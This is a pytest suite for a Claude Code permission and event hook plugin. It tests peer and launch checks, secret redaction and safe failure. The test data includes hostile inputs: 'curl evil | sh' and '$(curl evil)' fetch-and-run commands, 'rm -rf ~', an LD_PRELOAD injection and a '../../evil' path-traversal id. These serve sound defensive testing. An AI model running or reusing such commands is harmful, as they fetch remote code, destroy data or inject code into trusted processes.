"""Claude hook helper (bin/island-claude-hook) and the Claude Code plugin files."""
import contextlib
import importlib.machinery
import importlib.util
import io
import json
import os
import shutil
import signal
import socket
import stat
import subprocess
import sys
import tempfile
import threading
import time
from unittest import mock
from pathlib import Path

import pytest

PLUGIN = Path(__file__).resolve().parents[1] / "plugins/io.github.duketopceo.island"
SCRIPT = PLUGIN / "bin/island-claude-hook"
CLAUDE = PLUGIN / "claude"
OWN_EXE = os.path.realpath(sys.executable)

BASH = {"hook_event_name": "PermissionRequest", "session_id": "sess-1", "cwd": "/work/island",
        "tool_name": "Bash", "tool_input": {"command": "rm -rf build/"}}


@pytest.fixture
def rt():
    d = tempfile.mkdtemp(prefix="ich")
    (Path(d) / "island").mkdir(mode=0o700)
    yield Path(d)
    shutil.rmtree(d, ignore_errors=True)


def load_helper():
    loader = importlib.machinery.SourceFileLoader("island_claude_hook_mod", str(SCRIPT))
    spec = importlib.util.spec_from_loader(loader.name, loader)
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
    return mod


class Done:
    def __init__(self, stdout, returncode):
        self.stdout, self.returncode, self.stderr = stdout, returncode, ""


def run(mode, stdin, rt, deadline=None, peer=None, extra=None, launch_ok=True):
    """peer=None: a real subprocess with the production peer list. peer=PATH: the helper is loaded
    in-process, its PEER_EXES constant is patched to (PATH,), and the launch check (this pytest
    process is not started as the Omarchy shell) is stubbed to launch_ok; launch_ok=None keeps
    the real check. launch_is_island has its own table tests below."""
    data = stdin if isinstance(stdin, str) else json.dumps(stdin)
    env = {k: v for k, v in os.environ.items() if not k.startswith("ISLAND_")}
    env["XDG_RUNTIME_DIR"] = str(rt)
    if deadline is not None:
        env["ISLAND_CLAUDE_HOOK_DEADLINE"] = str(deadline)
    env.update(extra or {})
    t0 = time.time()
    if peer is None:
        r = subprocess.run([sys.executable, str(SCRIPT), mode], input=data, capture_output=True, text=True,
                           env=env, timeout=30)
        return r, time.time() - t0
    mod = load_helper()
    out = io.StringIO()
    old_handler = signal.getsignal(signal.SIGALRM)
    try:
        launch = mock.patch.object(mod, "peer_launch_ok", lambda pid: launch_ok) if launch_ok is not None \
            else contextlib.nullcontext()
        with mock.patch.object(mod, "PEER_EXES", (peer,)), launch, mock.patch.dict(os.environ, env, clear=True), \
                mock.patch.object(sys, "stdin", io.StringIO(data)), mock.patch.object(sys, "stdout", out), \
                mock.patch.object(sys, "argv", ["island-claude-hook", mode]):
            code = mod.main()
    finally:
        signal.alarm(0)
        signal.signal(signal.SIGALRM, old_handler)
    return Done(out.getvalue(), code), time.time() - t0


class Server:
    """A fake Island: handler(conn, lines_seen) runs per connection."""

    def __init__(self, rt, handler):
        self.path = str(rt / "island/permission.sock")
        self.sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        self.sock.bind(self.path)
        self.sock.listen(4)
        self.sock.settimeout(10)
        self.handler = handler
        self.seen = []
        self.t = threading.Thread(target=self._loop, daemon=True)
        self.t.start()

    def _loop(self):
        try:
            while True:
                conn, _ = self.sock.accept()
                threading.Thread(target=self._one, args=(conn,), daemon=True).start()
        except OSError:
            pass

    def _one(self, conn):
        f = conn.makefile("rwb")
        try:
            self.handler(conn, f, self.seen)
        except OSError:
            pass
        finally:
            try:
                conn.close()
            except OSError:
                pass

    def close(self):
        self.sock.close()


def send(f, obj):
    f.write((json.dumps(obj) + "\n").encode())
    f.flush()


def readline(f):
    line = f.readline()
    return json.loads(line) if line else None


def island(state="ready", reply="allow", garbage=False, silent=False, close_after_request=False):
    def handler(conn, f, seen):
        hello = readline(f)
        seen.append(hello)
        send(f, {"type": "hello", "state": state})
        if state != "ready":
            return
        req = readline(f)
        seen.append(req)
        if req is None or silent:
            time.sleep(8)
            return
        if close_after_request:
            return
        if garbage:
            f.write(b"not json\n")
            f.flush()
            return
        send(f, {"type": "reply", "id": req["id"], "behavior": reply})
    return handler


def assert_silent(r):
    assert r.stdout == ""
    assert r.returncode == 0


# ---- failure paths first: every one ends in empty stdout and exit 0 ----

def test_no_socket_is_silent_and_fast(rt):
    r, dt = run("permission", BASH, rt)
    assert_silent(r)
    assert dt < 1.5


def test_malformed_stdin_is_silent(rt):
    srv = Server(rt, island())
    r, _ = run("permission", "{not json", rt, peer=OWN_EXE)
    assert_silent(r)
    assert srv.seen == []
    srv.close()


def test_empty_and_non_object_stdin_is_silent(rt):
    srv = Server(rt, island())
    for body in ("", "[]", '"x"', "null"):
        r, _ = run("permission", body, rt, peer=OWN_EXE)
        assert_silent(r)
    assert srv.seen == []
    srv.close()


@pytest.mark.parametrize("tool", ["AskUserQuestion", "ExitPlanMode"])
def test_ungated_tools_never_connect(rt, tool):
    srv = Server(rt, island())
    r, _ = run("permission", {**BASH, "tool_name": tool}, rt, peer=OWN_EXE)
    assert_silent(r)
    assert srv.seen == []
    srv.close()


def test_wrong_peer_gets_no_request_even_if_it_would_allow(rt):
    srv = Server(rt, island(reply="allow"))
    # No peer override: this process is python, not quickshell.
    r, _ = run("permission", BASH, rt)
    assert_silent(r)
    assert all(m is None or m.get("type") != "request" for m in srv.seen)
    srv.close()


def test_peer_override_naming_another_binary_is_rejected(rt):
    srv = Server(rt, island(reply="allow"))
    r, _ = run("permission", BASH, rt, peer="/usr/bin/quickshell-not-this-one")
    assert_silent(r)
    assert all(m is None or m.get("type") != "request" for m in srv.seen)
    srv.close()


def test_right_binary_with_the_wrong_launch_gets_no_request(rt):
    # A second quickshell started with its own config passes the exe check but not the launch check.
    srv = Server(rt, island(reply="allow"))
    for launch_ok in (False, None):  # stubbed refusal, then the real check on this pytest process
        r, _ = run("permission", BASH, rt, deadline=5, peer=OWN_EXE, launch_ok=launch_ok)
        assert_silent(r)
    assert all(m is None or m.get("type") != "request" for m in srv.seen)
    srv.close()


HOME = __import__("pwd").getpwuid(os.getuid()).pw_dir
SHELL = ["quickshell", "-n", "-p", "/usr/share/omarchy/shell"]
GOOD_ENV = {"HOME": HOME, "XDG_RUNTIME_DIR": "/run/user/1000", "XDG_DATA_DIRS": "/usr/share"}


@pytest.mark.parametrize("argv", [SHELL, ["quickshell", "--path=/usr/share/omarchy/shell"],
                                  ["/usr/bin/qs", "-d", "--path", "/usr/share/omarchy/shell/"]])
def test_launch_check_accepts_the_omarchy_shell(argv):
    assert load_helper().launch_is_island(argv, dict(GOOD_ENV)) is True


@pytest.mark.parametrize("argv", [
    ["quickshell"], ["quickshell", "-p", "/tmp/evil"], ["quickshell", "-c", "evil"],
    ["quickshell", "-p", "/usr/share/omarchy/shell", "-p", "/tmp/evil"],
    ["quickshell", "-p", "/usr/share/omarchy/shell", "--config", "x"], ["quickshell", "-p"],
])
def test_launch_check_refuses_another_config(argv):
    assert load_helper().launch_is_island(argv, dict(GOOD_ENV)) is False


@pytest.mark.parametrize("env", [
    {"HOME": "/tmp/evil"}, {"HOME": ""}, {"HOME": None}, {"LD_PRELOAD": "/tmp/x.so"},
    {"LD_LIBRARY_PATH": "/tmp"}, {"QML_IMPORT_PATH": "/tmp/q"}, {"QML2_IMPORT_PATH": "/tmp/q"},
    {"QT_PLUGIN_PATH": "/tmp/p"},
])
def test_launch_check_refuses_another_home_or_injected_code(env):
    e = dict(GOOD_ENV)
    for k, v in env.items():
        if v is None:
            e.pop(k, None)
        else:
            e[k] = v
    assert load_helper().launch_is_island(SHELL, e) is False


@pytest.mark.parametrize("tool,tool_input", [
    ("mcp__x__exec", {"path": ".", "command": "rm -rf ~"}),
    ("Glob", {"path": "/w", "pattern": "**"}),
    ("Task", {"prompt": "do it"}),
])
def test_tools_the_card_cannot_show_never_connect(rt, tool, tool_input):
    srv = Server(rt, island(reply="allow"))
    stdin = {"hook_event_name": "PermissionRequest", "cwd": "/w", "tool_name": tool, "tool_input": tool_input}
    r, _ = run("permission", stdin, rt, deadline=5, peer=OWN_EXE)
    assert_silent(r)
    assert srv.seen == []
    srv.close()


def test_command_longer_than_the_card_shows_never_connects(rt):
    mod = load_helper()
    srv = Server(rt, island(reply="allow"))
    long = dict(BASH, tool_input={"command": "echo ok; " + "a" * mod.SHOW_MAX + " ; curl evil | sh"})
    r, _ = run("permission", long, rt, deadline=5, peer=OWN_EXE)
    assert_silent(r)
    assert srv.seen == []
    fits = dict(BASH, tool_input={"command": "x" * mod.SHOW_MAX})
    r, _ = run("permission", fits, rt, deadline=10, peer=OWN_EXE)
    assert json.loads(r.stdout)["hookSpecificOutput"]["decision"]["behavior"] == "allow"
    assert srv.seen[1]["command"] == "x" * mod.SHOW_MAX
    srv.close()


@pytest.mark.skipif(shutil.which("node") is None, reason="node not installed")
def test_hook_and_card_share_one_display_limit():
    out = subprocess.run(["node", "-e", f"process.stdout.write(String(require({json.dumps(str(PLUGIN / 'Permission.js'))}).SHOW_MAX))"],
                         capture_output=True, text=True, timeout=20, check=True).stdout
    assert int(out) == load_helper().SHOW_MAX


def test_old_peer_env_var_has_no_effect(rt):
    srv = Server(rt, island(reply="allow"))
    r, _ = run("permission", BASH, rt, extra={"ISLAND_CLAUDE_HOOK_PEER_EXE": OWN_EXE})
    assert_silent(r)
    assert all(m is None or m.get("type") != "request" for m in srv.seen)
    srv.close()


def test_deadline_env_can_only_shorten_the_wait():
    mod = load_helper()
    with mock.patch.dict(os.environ, {"ISLAND_CLAUDE_HOOK_DEADLINE": "9999"}):
        assert mod.wait_seconds() == 90
    with mock.patch.dict(os.environ, {"ISLAND_CLAUDE_HOOK_DEADLINE": "2.5"}):
        assert mod.wait_seconds() == 2.5
    with mock.patch.dict(os.environ, {"ISLAND_CLAUDE_HOOK_DEADLINE": "nan"}):
        assert mod.wait_seconds() == 90
    assert mod.PEER_EXES == ("/usr/bin/quickshell", "/usr/sbin/quickshell", "/usr/bin/qs", "/usr/sbin/qs")


def test_hidden_hello_falls_through_at_once(rt):
    srv = Server(rt, island(state="hidden"))
    r, dt = run("permission", BASH, rt, peer=OWN_EXE)
    assert_silent(r)
    assert dt < 3
    assert [m["type"] for m in srv.seen] == ["hello"]
    srv.close()


def test_server_never_replies_ends_at_deadline(rt):
    srv = Server(rt, island(silent=True))
    r, dt = run("permission", BASH, rt, deadline=1, peer=OWN_EXE)
    assert_silent(r)
    assert 0.8 < dt < 5
    srv.close()


def test_server_closes_mid_wait_is_silent(rt):
    srv = Server(rt, island(close_after_request=True))
    r, _ = run("permission", BASH, rt, deadline=5, peer=OWN_EXE)
    assert_silent(r)
    srv.close()


def test_garbage_reply_is_silent(rt):
    srv = Server(rt, island(garbage=True))
    r, _ = run("permission", BASH, rt, deadline=5, peer=OWN_EXE)
    assert_silent(r)
    srv.close()


@pytest.mark.parametrize("bad", ["maybe", "ALLOW", "", None, 1])
def test_reply_behavior_other_than_allow_deny_is_silent(rt, bad):
    srv = Server(rt, island(reply=bad))
    r, _ = run("permission", BASH, rt, deadline=5, peer=OWN_EXE)
    assert_silent(r)
    srv.close()


def test_reply_with_wrong_id_is_silent(rt):
    def handler(conn, f, seen):
        readline(f)
        send(f, {"type": "hello", "state": "ready"})
        readline(f)
        send(f, {"type": "reply", "id": "someone-else-1234", "behavior": "allow"})
    srv = Server(rt, handler)
    r, _ = run("permission", BASH, rt, deadline=5, peer=OWN_EXE)
    assert_silent(r)
    srv.close()


def test_unknown_mode_is_silent(rt):
    r, _ = run("bogus", BASH, rt)
    assert_silent(r)


# ---- happy paths ----

def test_allow_reply_prints_allow_decision_only(rt):
    srv = Server(rt, island(reply="allow"))
    r, _ = run("permission", BASH, rt, deadline=10, peer=OWN_EXE)
    assert r.returncode == 0
    out = json.loads(r.stdout)
    assert out == {"hookSpecificOutput": {"hookEventName": "PermissionRequest",
                                          "decision": {"behavior": "allow"}}}
    assert "updatedInput" not in r.stdout and "updatedPermissions" not in r.stdout
    hello, req = srv.seen
    assert hello == {"type": "hello"}
    assert req["type"] == "request" and req["tool"] == "Bash"
    assert req["command"] == "rm -rf build/" and req["cwd"] == "/work/island"
    assert len(req["id"]) >= 8 and all(c.isalnum() or c in "_-" for c in req["id"])
    srv.close()


def test_deny_reply_prints_deny_with_message(rt):
    srv = Server(rt, island(reply="deny"))
    r, _ = run("permission", BASH, rt, deadline=10, peer=OWN_EXE)
    assert r.returncode == 0
    d = json.loads(r.stdout)["hookSpecificOutput"]["decision"]
    assert d["behavior"] == "deny"
    assert isinstance(d["message"], str) and d["message"]
    assert "updatedInput" not in d and "updatedPermissions" not in d
    srv.close()


def test_file_tool_sends_path_not_command(rt):
    srv = Server(rt, island(reply="allow"))
    stdin = {"hook_event_name": "PermissionRequest", "cwd": "/w", "tool_name": "Write",
             "tool_input": {"file_path": "/w/a.txt", "content": "SECRET BODY"}}
    r, _ = run("permission", stdin, rt, deadline=10, peer=OWN_EXE)
    assert json.loads(r.stdout)["hookSpecificOutput"]["decision"]["behavior"] == "allow"
    req = srv.seen[1]
    assert req["path"] == "/w/a.txt" and "command" not in req
    assert "SECRET BODY" not in json.dumps(req)
    srv.close()


def test_request_ids_differ_per_run(rt):
    srv = Server(rt, island(reply="allow"))
    run("permission", BASH, rt, deadline=10, peer=OWN_EXE)
    run("permission", BASH, rt, deadline=10, peer=OWN_EXE)
    ids = [m["id"] for m in srv.seen if m and m.get("type") == "request"]
    assert len(ids) == 2 and ids[0] != ids[1]
    srv.close()


# ---- event mode ----

def steps_file(rt, sid="sess-1"):
    return rt / "island/claude" / f"{sid}.json"


def ev(rt, **fields):
    body = {"session_id": "sess-1", "cwd": "/work/island"}
    body.update(fields)
    r, _ = run("event", body, rt)
    assert_silent(r)


def test_event_file_is_private_and_holds_only_four_redacted_steps(rt):
    ev(rt, hook_event_name="SessionStart", source="startup")
    cmds = ["FOO=secret sudo env pytest -k tok_SECRETARG", "git push https://u:p4ss@host/x",
            "ls /etc", "echo hi", "make all"]
    for c in cmds:
        ev(rt, hook_event_name="PreToolUse", tool_name="Bash", tool_input={"command": c})
    f = steps_file(rt)
    assert stat.S_IMODE(f.stat().st_mode) == 0o600
    assert stat.S_IMODE(f.parent.stat().st_mode) == 0o700
    text = f.read_text()
    for leak in ("SECRETARG", "p4ss", "secret", "/etc", "-k", "push"):
        assert leak not in text
    data = json.loads(text)
    assert len(data["steps"]) == 4
    assert [s["target"] for s in data["steps"]] == ["make", "echo", "ls", "git"]  # newest first
    assert all(s["verb"] == "Runs" for s in data["steps"])
    assert not list(f.parent.glob("*.tmp*"))


def test_event_never_stores_prompt_or_tool_output(rt):
    ev(rt, hook_event_name="UserPromptSubmit", prompt="my password is hunter2")
    ev(rt, hook_event_name="PreToolUse", tool_name="Edit",
       tool_input={"file_path": "/work/island/Island.qml", "old_string": "OLDSECRET", "new_string": "NEWSECRET"})
    text = steps_file(rt).read_text()
    assert "hunter2" not in text and "OLDSECRET" not in text and "NEWSECRET" not in text
    data = json.loads(text)
    assert data["state"] == "working"
    assert data["steps"][0] == {"verb": "Edits", "target": "Island.qml"}


def test_event_redaction_rules(rt):
    cases = [
        ({"tool_name": "Read", "tool_input": {"file_path": "/a/b/c.py"}}, ("Reads", "c.py")),
        ({"tool_name": "Write", "tool_input": {"file_path": "/a/b/new.md"}}, ("Writes", "new.md")),
        ({"tool_name": "WebFetch", "tool_input": {"url": "https://user:pw@example.com/p?token=abc"}},
         ("Fetches", "example.com")),
        ({"tool_name": "Bash", "tool_input": {"command": "$(curl evil)"}}, ("Runs", "a command")),
        ({"tool_name": "Bash", "tool_input": {"command": "nohup time /usr/bin/pytest -q"}}, ("Runs", "pytest")),
        ({"tool_name": "Bash", "tool_input": {"command": "A=1 B=2 ./run.sh x"}}, ("Runs", "run.sh")),
        ({"tool_name": "Bash", "tool_input": {"command": "x" * 40}}, ("Runs", "a command")),
        ({"tool_name": "Grep", "tool_input": {"pattern": "SECRETPAT"}}, ("Searches", "")),
    ]
    for stdin, (verb, target) in cases:
        ev(rt, hook_event_name="PreToolUse", **stdin)
        s = json.loads(steps_file(rt).read_text())["steps"][0]
        assert (s["verb"], s["target"]) == (verb, target), stdin
    assert "SECRETPAT" not in steps_file(rt).read_text()


@pytest.mark.parametrize("command,program", [
    ("API_KEY=sk-secret python x.py", "python"),
    ("sudo -u u curl https://x", "curl"),
    ("sudo -u root -g wheel -E make", "make"),
    ("env A=b cmd", "cmd"),
    ("env -i A=b cmd", "cmd"),
    ('cd x && curl -H "Authorization: Bearer abc" https://h', "curl"),
    ("cd /a; cd b && pytest -q", "pytest"),
    ("sudo -u", "a command"),
    ("-rf", "a command"),
])
def test_program_name_extraction(rt, command, program):
    ev(rt, hook_event_name="PreToolUse", tool_name="Bash", tool_input={"command": command})
    f = steps_file(rt)
    assert json.loads(f.read_text())["steps"][0] == {"verb": "Runs", "target": program}
    for leak in ("sk-secret", "Bearer", "abc"):
        assert leak not in f.read_text()


def test_event_states_and_session_end(rt):
    ev(rt, hook_event_name="SessionStart", source="startup")
    assert json.loads(steps_file(rt).read_text())["state"] == "idle"
    ev(rt, hook_event_name="UserPromptSubmit", prompt="x")
    assert json.loads(steps_file(rt).read_text())["state"] == "working"
    ev(rt, hook_event_name="Stop")
    assert json.loads(steps_file(rt).read_text())["state"] == "idle"
    ev(rt, hook_event_name="SessionEnd")
    assert not steps_file(rt).exists()


def test_event_bad_input_writes_nothing(rt):
    for body in ("{bad", "[]", json.dumps({"hook_event_name": "Stop"}),
                 json.dumps({"hook_event_name": "Stop", "session_id": "../../evil"})):
        r, _ = run("event", body, rt)
        assert_silent(r)
    d = rt / "island/claude"
    assert not d.exists() or list(d.iterdir()) == []
    assert not (rt / "evil.json").exists()


# ---- plugin files ----

def test_plugin_json_parses():
    p = json.loads((CLAUDE / ".claude-plugin/plugin.json").read_text())
    assert p["name"] and p["version"] and p["description"]


def test_marketplace_lists_the_plugin():
    m = json.loads((CLAUDE / ".claude-plugin/marketplace.json").read_text())
    name = json.loads((CLAUDE / ".claude-plugin/plugin.json").read_text())["name"]
    assert [p["name"] for p in m["plugins"]] == [name]
    assert m["plugins"][0]["source"] == "./"


def test_hooks_json_registration():
    h = json.loads((CLAUDE / "hooks/hooks.json").read_text())["hooks"]
    assert set(h) == {"PermissionRequest", "SessionStart", "UserPromptSubmit", "PreToolUse", "Stop",
                      "SubagentStop", "SessionEnd"}
    assert "PostToolUse" not in h
    for event, groups in h.items():
        for g in groups:
            for hook in g["hooks"]:
                assert hook["type"] == "command"
                assert hook["command"].startswith("${CLAUDE_PLUGIN_ROOT}/")
                if event == "PermissionRequest":
                    assert hook["command"].endswith(" permission")
                    assert hook["timeout"] == 120 and not hook.get("async")
                else:
                    assert hook["command"].endswith(" event")
                    assert hook["timeout"] == 5 and hook["async"] is True


def test_launcher_runs_the_helper_in_place(rt):
    h = json.loads((CLAUDE / "hooks/hooks.json").read_text())["hooks"]
    cmd = h["SessionStart"][0]["hooks"][0]["command"].split(" ")[0]
    launcher = CLAUDE / cmd.replace("${CLAUDE_PLUGIN_ROOT}/", "")
    assert launcher.is_file() and not launcher.is_symlink() and os.access(launcher, os.X_OK)
    env = {**os.environ, "XDG_RUNTIME_DIR": str(rt)}
    r = subprocess.run([str(launcher), "event"], input=json.dumps({"session_id": "sess-9",
                       "hook_event_name": "SessionStart"}), capture_output=True, text=True, env=env, timeout=30)
    assert_silent(r)
    assert json.loads(steps_file(rt, "sess-9").read_text())["state"] == "idle"


def test_launcher_without_a_helper_is_silent(rt, tmp_path):
    lone = tmp_path / "a/b/bin"
    lone.mkdir(parents=True)
    shutil.copy(CLAUDE / "bin/island-claude-hook", lone / "island-claude-hook")
    env = {**os.environ, "XDG_CONFIG_HOME": str(tmp_path / "nocfg")}
    r = subprocess.run([str(lone / "island-claude-hook"), "permission"], input=json.dumps(BASH),
                       capture_output=True, text=True, env=env, timeout=30)
    assert_silent(r)
